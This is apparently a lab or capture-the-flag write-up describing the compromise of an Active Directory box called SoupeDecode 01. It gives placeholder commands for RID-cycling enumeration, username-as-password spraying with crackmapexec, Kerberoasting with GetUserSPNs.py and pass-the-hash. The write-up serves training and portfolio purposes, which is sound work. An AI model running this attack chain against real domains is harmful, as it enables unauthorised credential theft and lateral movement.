# SoupeDecode 01 — Active Directory Compromise

[← Back to README](../../README.md)

**Category:** Active Directory | **Status:** Completed

## Summary

First full Active Directory box completed end-to-end. Chained AD enumeration weaknesses into a full domain-credential compromise.

## Attack Chain

1. **RID brute forcing** — enumerated valid domain usernames via RID cycling
2. **Username-as-password spraying** — credential access using the enumerated usernames as passwords
3. **Kerberoasting** — extracted and cracked service account TGS tickets
4. **Pass-the-Hash** — used recovered credentials/hashes for lateral access

## Skills Demonstrated

Active Directory enumeration, credential spraying, Kerberos ticket abuse, hash-based authentication.

## Methodology

### Reconnaissance

```bash
nmap -sC -sV -oA nmap/soupedecode-01 <target-ip>
```

Key findings:
- LDAP, SMB, RPC, Kerberos exposed
- Domain controller identified
- NTLM signing not required

### Enumeration

```bash
crackmapexec smb <target-ip> -u '' -p '' --rid-brute
enum4linux-ng -A -C <target-ip> -oY enum4linux
```

Valid usernames enumerated via RID cycling.

### Credential Spraying

```bash
crackmapexec smb <target-ip> -u <user_list> -p <user_list> --continue-on-success
```

Successful authentication with username-as-password.

### Kerberoasting

```bash
GetUserSPNs.py <domain>/<user> -request -dc-ip <dc-ip>
```

Extracted service account TGS ticket and cracked offline.

### Pass-the-Hash

```bash
crackmapexec smb <target-ip> -u <user> -H <ntlm_hash> -d <domain>
```

Gained access to additional systems using recovered hash.

## Evidence & Artifacts

```
/home/kyle/security/engagements/active-directory/soupedecode-01/
├── nmap/
│   └── soupedecode-01.nmap
├── enum4linux/
│   └── enum4linux.txt
├── kerberoasting/
│   ├── tickets/
│   └── cracked.txt
└── notes.md
```

*Note: All flags, hashes, and credentials have been redacted from this public report.*
